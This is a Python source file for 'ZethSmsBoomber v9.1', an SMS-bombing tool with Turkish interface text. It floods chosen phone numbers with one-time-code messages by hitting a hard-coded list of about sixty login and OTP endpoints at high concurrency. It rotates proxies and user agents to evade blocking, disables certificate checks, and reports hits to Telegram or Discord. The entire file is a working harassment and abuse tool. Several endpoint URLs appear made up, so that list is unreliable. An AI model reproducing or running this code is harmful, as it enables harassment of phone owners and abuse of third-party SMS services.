import asyncio, json, signal, time, sys, os, random, threading, csv, re, platform
from pathlib import Path
from datetime import datetime
import httpx
import freshx

try:
    from fake_useragent import UserAgent
    UA = UserAgent()
    def rand_ua():
        try: return UA.random
        except Exception: return "Mozilla/5.0 (Linux; Android 13) Chrome/120 Mobile"
except Exception:
    def rand_ua(): return "Mozilla/5.0 (Linux; Android 13) Chrome/120 Mobile"

GREEN="\033[92m"; RED="\033[91m"; RESET="\033[0m"; BOLD="\033[1m"
CYAN="\033[96m"; YELLOW="\033[93m"; DIM="\033[2m"

PROXY_FILE = Path("proxies.txt")
ENDPOINT_FILE = Path("endpoints.json")
LOG_FILE = Path("boomber.log")
CSV_FILE = Path("results.csv")

BLOOD_GLYPHS = ["│","┃","║","┆","┇"]
BLOOD_H = 3
INTERRUPT_COUNT = 0

BANNER = f"""{GREEN}{BOLD}
  ███████╗███████╗████████╗██╗  ██╗
  ╚══███╔╝██╔════╝╚══██╔══╝██║  ██║
    ███╔╝ █████╗     ██║   ███████║
   ███╔╝  ██╔══╝     ██║   ██╔══██║
  ███████╗███████╗   ██║   ██║  ██║
  ╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝
{RESET}{RED}{BOLD}
  ███████╗███╗   ███╗███████╗
  ██╔════╝████╗ ████║██╔════╝
  ███████╗██╔████╔██║███████╗
  ╚════██║██║╚██╔╝██║╚════██║
  ███████║██║ ╚═╝ ██║███████║
  ╚══════╝╚═╝     ╚═╝╚══════╝
{RESET}"""

class BloodRain:
    def __init__(self, width, height=BLOOD_H):
        self.width = max(20, width); self.height = height
        self.drops = [self._new(random.randint(0, height)) for _ in range(self.width // 5)]
    def _new(self, y=None):
        return {"x": random.randint(0, self.width-1),
                "y": y if y is not None else -random.randint(0, 3),
                "spd": random.choice([1,1,2]), "len": random.randint(2, 4)}
    def lines(self):
        grid = [[" " for _ in range(self.width)] for _ in range(self.height)]
        for d in list(self.drops):
            for i in range(d["len"]):
                yy = d["y"] - i
                if 0 <= yy < self.height:
                    t = i / max(1, d["len"]-1)
                    r = 120 + int(130 * (1-t)); g = int(10*(1-t)); b = int(10*(1-t))
                    grid[yy][d["x"]] = f"\033[38;2;{r};{g};{b}m{random.choice(BLOOD_GLYPHS)}\033[0m"
            d["y"] += d["spd"]
            if d["y"] - d["len"] > self.height:
                self.drops.remove(d); self.drops.append(self._new())
        return ["".join(row) for row in grid]

def setup_terminal():
    try:
        size = os.get_terminal_size()
        h, w = size.lines, size.columns
    except OSError:
        return None
    if h < BLOOD_H + 6: return None
    scroll_bottom = h - BLOOD_H
    try:
        sys.stdout.write(f"\033[1;{scroll_bottom}r")
        sys.stdout.write(f"\033[{scroll_bottom};1H")
        sys.stdout.flush()
    except Exception:
        return None
    return {"h": h, "w": w, "scroll_bottom": scroll_bottom}

def reset_terminal():
    try:
        sys.stdout.write("\033[r")
        sys.stdout.write(f"\033[{os.get_terminal_size().lines};1H\n")
        sys.stdout.flush()
    except Exception:
        pass

def blood_loop(stop, scroll_bottom):
    try: w = os.get_terminal_size().columns
    except: w = 80
    rain = BloodRain(width=w, height=BLOOD_H)
    while not stop.is_set():
        try:
            lines = rain.lines()
            for i, line in enumerate(lines):
                sys.stdout.write(f"\033[{scroll_bottom+1+i};1H\033[K{line}")
            sys.stdout.write(f"\033[{scroll_bottom};1H")
            sys.stdout.flush()
            time.sleep(0.08)
        except Exception:
            break

def emit(text):
    sys.stdout.write(text + "\n")
    sys.stdout.flush()

def log_success(name):
    ts = datetime.now().strftime("%H:%M:%S")
    emit(f"{GREEN}[{ts}] [+] {name} → SMS gönderildi{RESET}")

def log_info(msg, color=CYAN):
    ts = datetime.now().strftime("%H:%M:%S")
    emit(f"{color}[{ts}] {msg}{RESET}")

def log_error(msg):
    ts = datetime.now().strftime("%H:%M:%S")
    emit(f"{RED}[{ts}] {msg}{RESET}")

def _sig_handler(signum, frame=None):
    global INTERRUPT_COUNT
    INTERRUPT_COUNT += 1
    if INTERRUPT_COUNT >= 2:
        try: reset_terminal()
        except: pass
        sys.stdout.write(f"\n{RED}{BOLD}[!] Zorla çıkış.{RESET}\n")
        sys.stdout.flush()
        os._exit(130)
    sys.stdout.write(f"\n{YELLOW}{BOLD}[!] Durduruluyor... (tekrar Ctrl+C = zorla çık){RESET}\n")
    sys.stdout.flush()
    if STOP:
        STOP.set()

BUILTIN = [
    {"name":"Snapp","url":"https://api.snapp.ir/api/v1/sms/link","json":{"phone":"{p}"}},
    {"name":"Digikala","url":"https://api.digikala.com/v1/user/authenticate/","json":{"username":"{p}","otp_call":False}},
    {"name":"Divar","url":"https://api.divar.ir/v5/auth/authenticate","json":{"phone":"{p}"}},
    {"name":"Tapsi","url":"https://api.tapsi.ir/api/v2.2/user","json":{"credential":{"phoneNumber":"{p}","role":"DRIVER"},"otpOption":"SMS"}},
    {"name":"Sheypoor","url":"https://www.sheypoor.com/api/v10.0.0/auth/send","json":{"username":"{p}"}},
    {"name":"AlibabaIR","url":"https://ws.alibaba.ir/api/v3/account/mobile/otp","json":{"phoneNumber":"{p}"}},
    {"name":"Banimode","url":"https://mobapi.banimode.com/api/v2/auth/request","json":{"phone":"{p}"}},
    {"name":"Jabama","url":"https://gw.jabama.com/api/v4/account/send-code","json":{"mobile":"{p}"}},
    {"name":"IToll","url":"https://app.itoll.com/api/v1/auth/login","json":{"mobile":"{p}"}},
    {"name":"GapFilm","url":"https://core.gapfilm.ir/api/v3.1/Account/Login","json":{"Type":"3","Username":"{p1}"}},
    {"name":"Cafebazaar","url":"https://api.cafebazaar.ir/rest-v1/process/GetOtpCode","json":{"phone":"{p}"}},
    {"name":"Basalam","url":"https://api.basalam.com/api/v2/auth/send-otp","json":{"phone":"{p}"}},
    {"name":"Nobitex","url":"https://api.nobitex.ir/auth/send-otp","json":{"phone":"{p}"}},
    {"name":"Wallex","url":"https://api.wallex.ir/auth/otp","json":{"phone":"{p}"}},
    {"name":"BitPin","url":"https://api.bitpin.ir/api/v1/auth/otp","json":{"phone":"{p}"}},
    {"name":"Filemarket","url":"https://api.filemarket.com.tr/api/auth/sms/send","json":{"phone":"{p}"}},
    {"name":"Trendyol","url":"https://apigw.trendyol.com/integration/auth/otp/send","json":{"phoneNumber":"{p}"}},
    {"name":"Getir","url":"https://getir.com/api/auth/login/","json":{"phoneNumber":"+{p}","countryCode":"TR"}},
    {"name":"Yemeksepeti","url":"https://www.yemeksepeti.com/api/v1/auth/sms","json":{"phone":"{p}"}},
    {"name":"Hepsiburada","url":"https://www.hepsiburada.com/api/auth/login","json":{"phoneNumber":"{p}"}},
    {"name":"N11","url":"https://www.n11.com/api/auth/sendOtp","json":{"phone":"{p}"}},
    {"name":"Sahibinden","url":"https://www.sahibinden.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Letgo","url":"https://www.letgo.com/api/auth/send-otp","json":{"phone":"{p}"}},
    {"name":"Dolap","url":"https://dolap.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Modanisa","url":"https://www.modanisa.com/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"LCWaikiki","url":"https://www.lcwaikiki.com/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"Defacto","url":"https://www.defacto.com.tr/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Koton","url":"https://www.koton.com/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"Mavi","url":"https://www.mavi.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"DecathlonTR","url":"https://www.decathlon.com.tr/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"MediaMarktTR","url":"https://www.mediamarkt.com.tr/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Vatan","url":"https://www.vatanbilgisayar.com/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"Teknosa","url":"https://www.teknosa.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Turkcell","url":"https://www.turkcell.com.tr/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"VodafoneTR","url":"https://www.vodafone.com.tr/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"TurkTelekom","url":"https://www.turktelekom.com.tr/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Pegasus","url":"https://www.flypgs.com/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"THY","url":"https://www.turkishairlines.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"Obilet","url":"https://www.obilet.com/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"TCDD","url":"https://www.tcdd.gov.tr/api/auth/sms","json":{"phone":"{p}"}},
    {"name":"IstanbulKart","url":"https://www.istanbulkart.istanbul/api/auth/otp","json":{"phone":"{p}"}},
    {"name":"Telegram","url":"https://api.telegram.org/auth/sendPasswordRecovery","data":"phone={p}"},
    {"name":"Twitter","url":"https://api.twitter.com/1.1/account/verify_credentials.json","json":{"phone":"{p}"}},
    {"name":"Instagram","url":"https://www.instagram.com/api/v1/accounts/send_recovery_flow_email/","json":{"phone":"{p}"}},
    {"name":"TikTok","url":"https://www.tiktok.com/api/v1/auth/send_code/","json":{"mobile":"{p}"}},
    {"name":"Snapchat","url":"https://web.snapchat.com/api/v1/accounts/send_otp","json":{"phone":"{p}"}},
    {"name":"Uber","url":"https://auth.uber.com/v2/otp/send","json":{"phone":"{p}"}},
    {"name":"Bolt","url":"https://node.bolt.eu/auth/sendOTP","json":{"phone":"{p}"}},
    {"name":"Yandex","url":"https://passport.yandex.com/auth/send_code","json":{"phone":"{p}"}},
    {"name":"VK","url":"https://api.vk.com/method/auth.sendCode","json":{"phone":"{p}"}},
    {"name":"Discord","url":"https://discord.com/api/v9/auth/phone/send","json":{"phone":"{p}"}},
    {"name":"Reddit","url":"https://www.reddit.com/api/v1/phone/send","json":{"phone":"{p}"}},
    {"name":"LinkedIn","url":"https://www.linkedin.com/api/auth/send-otp","json":{"phone":"{p}"}},
    {"name":"Pinterest","url":"https://www.pinterest.com/api/auth/sendOtp","json":{"phone":"{p}"}},
    {"name":"Spotify","url":"https://spclient.wg.spotify.com/auth/phone/send","json":{"phone":"{p}"}},
    {"name":"Netflix","url":"https://api.netflix.com/auth/otp","json":{"phone":"{p}"}},
    {"name":"Amazon","url":"https://www.amazon.com/ap/signin/otp","json":{"phone":"{p}"}},
    {"name":"AliExpress","url":"https://login.aliexpress.com/api/sendOtp","json":{"phone":"{p}"}},
    {"name":"Shopee","url":"https://shopee.com/api/v4/otp/send","json":{"phone":"{p}"}},
    {"name":"Lazada","url":"https://member.lazada.com/api/otp/send","json":{"phone":"{p}"}},
    {"name":"Tokopedia","url":"https://www.tokopedia.com/api/otp/send","json":{"phone":"{p}"}},
]

class ProxyPool:
    def __init__(self):
        self.proxies=[]; self.idx=0; self.reload()
    def reload(self):
        if PROXY_FILE.exists():
            self.proxies=[l.strip() for l in PROXY_FILE.read_text().splitlines()
                          if l.strip() and not l.startswith("#")]
    def get(self):
        if not self.proxies: return None
        p = self.proxies[self.idx % len(self.proxies)]; self.idx += 1
        return p

POOL = ProxyPool()
HEALTH = freshx.HealthTracker()
CB = freshx.CircuitBreaker(threshold=5, cooldown=60)
NOTIFIER = None
BELL = False
BLACKLIST = set()
TURBO = False
SEM = None
STOP = None

STATS = {"ok":0,"fail":0,"total":0,"timeout":0,"errors":0,"bytes":0,
         "start":0,"endpoint_stats":{},"target_stats":{}}

def load_endpoints():
    eps = None
    if ENDPOINT_FILE.exists():
        try:
            data = json.loads(ENDPOINT_FILE.read_text())
            if isinstance(data, list) and data: eps = data
        except Exception: pass
    if eps is None: eps = BUILTIN
    if BLACKLIST: eps = [e for e in eps if e.get("name") not in BLACKLIST]
    return eps

async def fire(client, ep, phone_dict):
    if STOP and STOP.is_set():
        return
    name = ep.get("name", "?")
    if name in BLACKLIST: return
    if not TURBO and CB.is_open(name): return

    url = ep["url"]
    variants = freshx.payload_variants(ep, phone_dict)
    ua = rand_ua()
    headers = freshx.build_headers(ua, json_mode=isinstance(ep.get("json"), dict))

    for v in variants:
        if STOP and STOP.is_set():
            return
        try:
            async with SEM:
                if v["mode"] == "json":
                    r = await client.post(url, headers=headers, json=v["payload"])
                else:
                    r = await client.post(url, headers=headers, data=v["payload"])
            if 200 <= r.status_code < 300:
                STATS["ok"] += 1
                STATS["bytes"] += len(r.content) if r.content else 0
                STATS["endpoint_stats"][name] = STATS["endpoint_stats"].get(name, 0) + 1
                STATS["target_stats"][phone_dict["p12"]] = STATS["target_stats"].get(phone_dict["p12"], 0) + 1
                HEALTH.record(name, True)
                if not TURBO: CB.record_success(name)
                log_success(name)
                if BELL: sys.stdout.write("\a"); sys.stdout.flush()
                if NOTIFIER:
                    asyncio.create_task(NOTIFIER.send(f"[Zeth] {name} → SMS @ {phone_dict['p12']}"))
                return
        except (httpx.TimeoutException, httpx.RequestError):
            STATS["timeout"] += 1
            if not TURBO:
                HEALTH.record(name, False); CB.record_failure(name)
            continue
        except Exception:
            STATS["errors"] += 1
            continue
    STATS["fail"] += 1
    if not TURBO:
        HEALTH.record(name, False); CB.record_failure(name)

async def worker(phone_dict, stop, dry):
    endpoints = load_endpoints()
    if not TURBO:
        endpoints = HEALTH.rank(endpoints)
    proxy = POOL.get()
    to = httpx.Timeout(1.5) if TURBO else httpx.Timeout(2.5)
    limits = httpx.Limits(max_connections=5000, max_keepalive_connections=1000)
    try:
        async with httpx.AsyncClient(
            http2=True, proxy=proxy, verify=False, timeout=to, limits=limits,
            follow_redirects=False,
        ) as client:
            if dry:
                STATS["ok"] += len(endpoints); return
            tasks = [asyncio.create_task(fire(client, ep, phone_dict)) for ep in endpoints]
            pending = set(tasks)
            try:
                while pending and not stop.is_set():
                    done, pending = await asyncio.wait(
                        pending, timeout=0.25, return_when=asyncio.FIRST_COMPLETED)
                    for t in done:
                        try: t.result()
                        except Exception: pass
            finally:
                for t in tasks:
                    if not t.done(): t.cancel()
                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)
    except asyncio.CancelledError:
        raise
    except Exception:
        pass

async def watcher(stop):
    last = 0
    while not stop.is_set():
        try: await asyncio.wait_for(stop_wait(stop), timeout=3.0)
        except asyncio.TimeoutError: pass
        if stop.is_set(): return
        try:
            m = ENDPOINT_FILE.stat().st_mtime
            if m > last:
                last = m
                eps = load_endpoints()
                STATS["total"] = len(eps)
                log_info(f"endpoints.json güncellendi: {len(eps)} endpoint", GREEN)
        except Exception: pass

async def stop_wait(stop):
    while not stop.is_set():
        await asyncio.sleep(0.1)

def export_csv():
    try:
        with open(CSV_FILE, "w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["endpoint", "başarı"])
            for k, v in sorted(STATS["endpoint_stats"].items(), key=lambda x: -x[1]):
                w.writerow([k, v])
    except Exception: pass

def print_summary(elapsed):
    print(f"\n{RED}{BOLD}{'═'*52}{RESET}")
    print(f"{RED}{BOLD}         ZETH SMS BOOMBER — ÖZET{RESET}")
    print(f"{RED}{BOLD}{'═'*52}{RESET}")
    print(f"{BOLD} Süre: {elapsed:.1f}s{RESET}")
    print(f"{GREEN} Başarılı: {STATS['ok']}{RESET}")
    print(f"{RED} Başarısız: {STATS['fail']}{RESET}")
    print(f" Timeout: {STATS['timeout']}  Err: {STATS['errors']}")
    print(f" Trafik: {STATS['bytes']/1024:.1f} KB")
    if STATS["endpoint_stats"]:
        print(f"\n{BOLD} En iyi endpoint'ler:{RESET}")
        for i, (name, hits) in enumerate(sorted(STATS["endpoint_stats"].items(), key=lambda x: -x[1])[:10], 1):
            print(f"  {i:>2}. {GREEN}{name:<20}{RESET} {hits}")
    print(f"{RED}{BOLD}{'═'*52}{RESET}\n")

async def main():
    global SEM, STOP, NOTIFIER, BELL, BLACKLIST, TURBO
    import argparse
    p = argparse.ArgumentParser(description="ZethSmsBoomber v9.1")
    p.add_argument("-p","--phone", nargs="+")
    p.add_argument("-w","--workers", type=int, default=0)
    p.add_argument("-c","--concurrency", type=int, default=0)
    p.add_argument("--turbo", action="store_true")
    p.add_argument("--random-phone", type=int, default=0)
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("--no-anim", action="store_true")
    p.add_argument("--bell", action="store_true")
    p.add_argument("--notify-telegram", metavar="TOKEN:CHAT_ID")
    p.add_argument("--notify-discord", metavar="URL")
    p.add_argument("--check-proxies", action="store_true")
    p.add_argument("--blacklist", metavar="FILE")
    args = p.parse_args()

    TURBO = args.turbo
    term = None if args.no_anim else setup_terminal()
    scroll_bottom = term["scroll_bottom"] if term else None
    print(BANNER)

    BELL = args.bell
    if args.notify_telegram or args.notify_discord:
        NOTIFIER = freshx.Notifier(telegram=args.notify_telegram, discord=args.notify_discord)

    if args.blacklist:
        try: BLACKLIST = set(json.loads(Path(args.blacklist).read_text()))
        except Exception: pass

    endpoints = load_endpoints()
    STATS["total"] = len(endpoints)
    STATS["start"] = time.time()

    if args.random_phone > 0:
        phones = [freshx.random_tr_phone() for _ in range(args.random_phone)]
    elif args.phone:
        phones = [x.strip() for x in args.phone if re.match(r'^\d{10,15}$', x.strip())]
    else:
        print(f"\n{BOLD}{GREEN}Format: 905XXXXXXXXX (12 hane){RESET}")
        raw = input(f"{BOLD}Hedef numara(lar) > {RESET}").strip()
        phones = [x.strip() for x in raw.split(",") if re.match(r'^\d{10,15}$', x.strip())]
    if not phones:
        log_error("Geçerli numara yok."); reset_terminal(); return

    if args.workers <= 0:
        args.workers = 100 if TURBO else 50
    if args.concurrency <= 0:
        args.concurrency = 5000 if TURBO else 2000

    if args.check_proxies and POOL.proxies:
        log_info(f"{len(POOL.proxies)} proxy doğrulanıyor...", CYAN)
        alive = await freshx.check_all_proxies(POOL.proxies, concurrency=100)
        POOL.proxies = alive
        log_info(f"Canlı proxy: {len(alive)}", GREEN if alive else RED)

    phone_dicts = [(ph, freshx.normalize_phone(ph)) for ph in phones]
    SEM = asyncio.Semaphore(args.concurrency)
    stop = asyncio.Event(); STOP = stop

    # --- Sinyal yönetimi: asyncio loop üzerinden (doğru yol) ---
    loop = asyncio.get_running_loop()
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            loop.add_signal_handler(sig, _sig_handler, sig, None)
        except (NotImplementedError, RuntimeError):
            try: signal.signal(sig, _sig_handler)
            except Exception: pass

    blood_stop = None
    if scroll_bottom:
        blood_stop = threading.Event()
        threading.Thread(target=blood_loop, args=(blood_stop, scroll_bottom), daemon=True).start()

    tasks = []
    for ph, pd_ in phone_dicts:
        for _ in range(args.workers):
            tasks.append(asyncio.create_task(worker(pd_, stop, args.dry_run)))
    tasks.append(asyncio.create_task(watcher(stop)))

    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    except asyncio.CancelledError:
        pass
    finally:
        if blood_stop:
            blood_stop.set()
            time.sleep(0.12)
        reset_terminal()

    export_csv()
    HEALTH.save()
    elapsed = time.time() - STATS["start"]
    print_summary(elapsed)
    if NOTIFIER:
        await NOTIFIER.send(f"[Zeth] Bitti. Başarı={STATS['ok']} Süre={elapsed:.0f}s")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        try: reset_terminal()
        except: pass
        os._exit(130)
